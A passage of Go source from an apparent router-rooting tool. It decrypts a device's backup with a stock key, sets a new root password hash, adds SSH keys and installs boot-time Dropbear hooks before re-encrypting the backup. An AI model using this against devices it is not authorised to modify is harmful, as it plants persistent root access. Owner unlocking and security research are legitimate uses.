	return nil
}

func findRelative(root, rel string) string {
	direct := filepath.Join(root, filepath.FromSlash(rel))
	if _, err := os.Lstat(direct); err == nil {
		return direct
	}
	var matched string
	_ = filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err != nil || matched != "" {
			return nil
		}
		r, _ := filepath.Rel(root, p)
		slash := filepath.ToSlash(r)
		if slash == rel || strings.HasSuffix(slash, "/"+rel) {
			matched = p
		}
		return nil
	})
	return matched
}

func Breeze(ctx context.Context, cfg *sources.Config, opts BreezeOptions, log *logx.Logger) (string, error) {
	outPath := opts.Out
	if outPath == "" {
		outPath = cfg.Defaults.BreezeOutput
	}
	srcAbs, err := filepath.Abs(opts.Source)
	if err != nil {
		return "", err
	}
	outAbs, err := filepath.Abs(outPath)
	if err != nil {
		return "", err
	}
	if err := sysx.RequireTools("openssl"); err != nil {
		return "", err
	}
	if srcAbs == outAbs {
		return "", errors.New("output path matches source; pick a separate --out")
	}

	var pubkey string
	if opts.KeyPath != "" {
		pubkey, err = ValidatePublicKey(opts.KeyPath)
		if err != nil {
			return "", err
		}
	}
	if opts.RootPassword != "" && len(opts.RootPassword) < PasswordMin {
		return "", fmt.Errorf("root password must be at least %d characters", PasswordMin)
	}
	if opts.DryRun {
		if _, serr := os.Stat(srcAbs); serr != nil {
			log.Warn("Source backup file not found yet: %s", srcAbs)
		}
		if opts.RootPassword == "" && pubkey == "" {
			log.Warn("Neither --root-password nor --key specified; live run will require at least one")
		}
		log.Info("[DRY-RUN] Breeze plan: source=%s out=%s key=%s force=%t", srcAbs, outAbs, fallback(opts.KeyPath, "none"), opts.Force)
		return outAbs, nil
	}
	if _, err := os.Stat(srcAbs); err != nil {
		return "", fmt.Errorf("backup file not found: %s", srcAbs)
	}
	if _, err := os.Stat(outAbs); err == nil && !opts.Force {
		return "", fmt.Errorf("%s exists; pass --force to overwrite", outAbs)
	}
	if opts.RootPassword == "" && pubkey == "" {
		return "", errors.New("provide either --root-password or --key")
	}
	if opts.RootPassword != "" {
		log.RegisterSecret(opts.RootPassword)
	}

	work, err := os.MkdirTemp("", "jioidu-breeze-*")
	if err != nil {
		return "", err
	}
	defer os.RemoveAll(work)

	decTarGz := filepath.Join(work, "dec.tar.gz")
	if err := opensslCrypt(ctx, log, true, cfg.Defaults.StockBackupKey, srcAbs, decTarGz); err != nil {
		return "", err
	}
	root := filepath.Join(work, "root")
	if err := os.MkdirAll(root, 0o755); err != nil {
		return "", err
	}
	if err := safeExtractTarGz(decTarGz, root); err != nil {
		return "", err
	}

	shadow := findRelative(root, "etc/shadow")
	if shadow == "" {
		return "", errors.New("decrypted archive missing etc/shadow")
	}
	if opts.RootPassword != "" {
		salt := opts.Salt
		if salt == "" {
			salt = randomHex(4)
		}
		if !saltRe.MatchString(salt) {
			return "", errors.New("salt must match [./0-9A-Za-z]{1,8}")
		}
		cmd := fmt.Sprintf("printf '%%s\\n' \"$PW\" | openssl passwd -1 -salt %s -stdin", salt)
		res, err := sysx.RunCmdEnv(ctx, log, map[string]string{"PW": opts.RootPassword}, "sh", "-c", cmd)
		if err != nil || !strings.HasPrefix(strings.TrimSpace(res.Stdout), "$1$") {
			return "", fmt.Errorf("openssl passwd failed: %s", strings.TrimSpace(res.Stderr))
		}
		pwHash := strings.TrimSpace(res.Stdout)
		raw, err := os.ReadFile(shadow)
		if err != nil {
			return "", err
		}
		lines := strings.Split(string(raw), "\n")
		replaced := false
		for idx, line := range lines {
			if strings.HasPrefix(line, "root:") {
				fields := strings.Split(line, ":")
				if len(fields) >= 2 {
					fields[1] = pwHash
					lines[idx] = strings.Join(fields, ":")
					replaced = true
					break
				}
			}
		}
		if !replaced {
			return "", errors.New("etc/shadow has no root entry")
		}
		if err := os.WriteFile(shadow, []byte(strings.Join(lines, "\n")), 0o600); err != nil {
			return "", err
		}
	}

	if pubkey != "" {
		for _, rel := range []string{"etc/dropbear/authorized_keys", "root/.ssh/authorized_keys"} {
			p, err := safeHookDest(root, rel)
			if err != nil {
				return "", err
			}
			var existing []string
			if raw, rerr := os.ReadFile(p); rerr == nil {
				sc := bufio.NewScanner(bytes.NewReader(raw))
				for sc.Scan() {
					if ln := strings.TrimSpace(sc.Text()); ln != "" && ln != pubkey {
						existing = append(existing, ln)
					}
				}
			}
			existing = append(existing, pubkey)
			_ = os.MkdirAll(filepath.Dir(p), 0o700)
			if err := os.WriteFile(p, []byte(strings.Join(existing, "\n")+"\n"), 0o600); err != nil {
				return "", err
			}
		}
	}

	if err := installBreezeHooks(root); err != nil {
		return "", err
	}

	modTarGz := filepath.Join(work, "mod.tar.gz")
	if err := packTarGzRoot(root, modTarGz); err != nil {
		return "", err
	}
	if err := os.MkdirAll(filepath.Dir(outAbs), 0o755); err != nil {
		return "", err
	}
	outTmpFile, err := os.CreateTemp(filepath.Dir(outAbs), ".breeze-*.tmp")
	if err != nil {
		return "", err
	}
	outTmp := outTmpFile.Name()
	_ = outTmpFile.Close()
	defer os.Remove(outTmp)

	if err := opensslCrypt(ctx, log, false, cfg.Defaults.StockBackupKey, modTarGz, outTmp); err != nil {
		return "", err
	}
	_ = os.Chmod(outTmp, 0o600)

	verifyTarGz := filepath.Join(work, "verify.tar.gz")
	if err := opensslCrypt(ctx, log, true, cfg.Defaults.StockBackupKey, outTmp, verifyTarGz); err != nil {
		return "", err
	}
	if err := verifyModArchive(verifyTarGz); err != nil {
		return "", err
	}
	if err := os.Rename(outTmp, outAbs); err != nil {
		return "", err
	}
	log.OK("Modified encrypted backup verified: %s (chmod 600)", outAbs)
	return outAbs, nil
}

func safeHookDest(root, rel string) (string, error) {
	base, err := filepath.EvalSymlinks(root)
	if err != nil {
		return "", err
	}
	cleaned := filepath.FromSlash(rel)
	if filepath.IsAbs(cleaned) {
		return "", fmt.Errorf("hook path must be relative: %s", rel)
	}
	dest := filepath.Join(base, cleaned)
	relCheck, err := filepath.Rel(base, dest)
	if err != nil || relCheck == ".." || strings.HasPrefix(relCheck, ".."+string(filepath.Separator)) {
		return "", fmt.Errorf("hook path escapes archive: %s", rel)
	}
	cur := base
	for _, seg := range strings.Split(relCheck, string(filepath.Separator)) {
		if seg == "" || seg == "." {
			continue
		}
		cur = filepath.Join(cur, seg)
		if st, lerr := os.Lstat(cur); lerr == nil && (st.Mode()&os.ModeSymlink != 0) {
			return "", fmt.Errorf("hook path traverses symlink: %s", cur)
		}
	}
	if err := os.MkdirAll(filepath.Dir(dest), 0o755); err != nil {
		return "", err
	}
	return dest, nil
}

func insertBeforeExit(path, line string) error {
	raw, _ := os.ReadFile(path)
	lines := strings.Split(strings.TrimRight(string(raw), "\n"), "\n")
	if len(lines) == 1 && lines[0] == "" {
		lines = nil
	}
	for _, l := range lines {
		if l == line {
			return nil
		}
	}
	inserted := false
	for i := len(lines) - 1; i >= 0; i-- {
		if strings.TrimSpace(lines[i]) == "exit 0" {
			lines = append(lines[:i], append([]string{line}, lines[i:]...)...)
			inserted = true
			break
		}
	}
	if !inserted {
		lines = append(lines, line)
	}
	return os.WriteFile(path, []byte(strings.Join(lines, "\n")+"\n"), 0o755)
}

func appendLine(path, line string) error {
	raw, _ := os.ReadFile(path)
	for _, l := range strings.Split(string(raw), "\n") {
		if l == line {
			return nil
		}
	}
	prefix := strings.TrimRight(string(raw), "\n")
	if prefix != "" {
		prefix += "\n"
	}
	return os.WriteFile(path, []byte(prefix+line+"\n"), 0o755)
}

func installBreezeHooks(root string) error {
	rcLocal, err := safeHookDest(root, "etc/rc.local")
	if err != nil {
		return err
	}
	if err := insertBeforeExit(rcLocal, DropbearStart); err != nil {
		return err
	}
	if fwCfg := findRelative(root, "etc/config/firewall"); fwCfg != "" {
		if raw, _ := os.ReadFile(fwCfg); strings.Contains(string(raw), "firewall.user") {
			if fwUser, err := safeHookDest(root, "etc/firewall.user"); err == nil {
				if err := appendLine(fwUser, DropbearStart); err != nil {
					return err
				}
			}
		}
	}
	mwanUser, err := safeHookDest(root, "etc/mwan3.user")
	if err != nil {
		return err
	}
	if err := appendLine(mwanUser, DropbearStart); err != nil {
		return err
	}
	initP, err := safeHookDest(root, "etc/init.d/idu-ssh")
	if err != nil {
		return err
	}
	if err := os.WriteFile(initP, []byte(IDUSSHInitBody), 0o755); err != nil {
		return err
	}
	rcDir := filepath.Join(root, "etc", "rc.d")
	if err := os.MkdirAll(rcDir, 0o755); err != nil {
		return err
	}
	for _, linkName := range []string{"S99idu-ssh", "K01idu-ssh"} {
		lp := filepath.Join(rcDir, linkName)
		_ = os.Remove(lp)
		if err := os.Symlink("../init.d/idu-ssh", lp); err != nil {
			return err
		}
	}
	return nil
}

func packTarGzRoot(srcDir, dstGz string) error {
	f, err := os.OpenFile(dstGz, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0o600)
	if err != nil {
		return err
	}
	gw := gzip.NewWriter(f)
	tw := tar.NewWriter(gw)

	if err := filepath.Walk(srcDir, func(path string, info os.FileInfo, walkErr error) error {
		if walkErr != nil {
			return walkErr
		}
		rel, err := filepath.Rel(srcDir, path)
		if err != nil || rel == "." {
			return err
		}
		var link string
		if info.Mode()&os.ModeSymlink != 0 {
			link, err = os.Readlink(path)
			if err != nil {
				return err
			}
		}
		hdr, err := tar.FileInfoHeader(info, link)
		if err != nil {
			return err
		}
		hdr.Name = "./" + filepath.ToSlash(rel)
		if info.IsDir() && !strings.HasSuffix(hdr.Name, "/") {
			hdr.Name += "/"
		}
		hdr.Uid, hdr.Gid = 0, 0
		hdr.Uname, hdr.Gname = "root", "root"
		if err := tw.WriteHeader(hdr); err != nil {
			return err
		}
		if info.Mode().IsRegular() {
			rf, err := os.Open(path)
			if err != nil {
				return err
			}
			_, cpErr := io.Copy(tw, rf)
			_ = rf.Close()
			if cpErr != nil {
				return cpErr
			}
		}
		return nil
	}); err != nil {
		_ = tw.Close()
		_ = gw.Close()
		_ = f.Close()
		return err
	}
	if err := tw.Close(); err != nil {
		_ = gw.Close()
		_ = f.Close()
		return err
	}
	if err := gw.Close(); err != nil {
		_ = f.Close()
		return err
	}
	return f.Close()
}

func verifyModArchive(tarGz string) error {
	f, err := os.Open(tarGz)
	if err != nil {
		return err
	}
	defer f.Close()
	gr, err := gzip.NewReader(f)
	if err != nil {
		return err
	}
	defer gr.Close()
	tr := tar.NewReader(gr)
	hasShadow, hasHook := false, false
	for {
		hdr, err := tr.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			return err
		}
		if hdr.Uid != 0 || hdr.Gid != 0 {
			return fmt.Errorf("rebuilt archive contains non-root owner uid=%d gid=%d on %s", hdr.Uid, hdr.Gid, hdr.Name)
		}
		n := strings.TrimSuffix(hdr.Name, "/")
		if strings.HasSuffix(n, "etc/shadow") {
			hasShadow = true
		}
		if strings.HasSuffix(n, "etc/rc.local") {
			body, _ := io.ReadAll(tr)
			if strings.Contains(string(body), DropbearStart) {
				hasHook = true
			}
		}
	}
	if !hasShadow || !hasHook {
		return fmt.Errorf("rebuilt archive integrity failed (shadow=%t hook=%t)", hasShadow, hasHook)
	}
	return nil
}
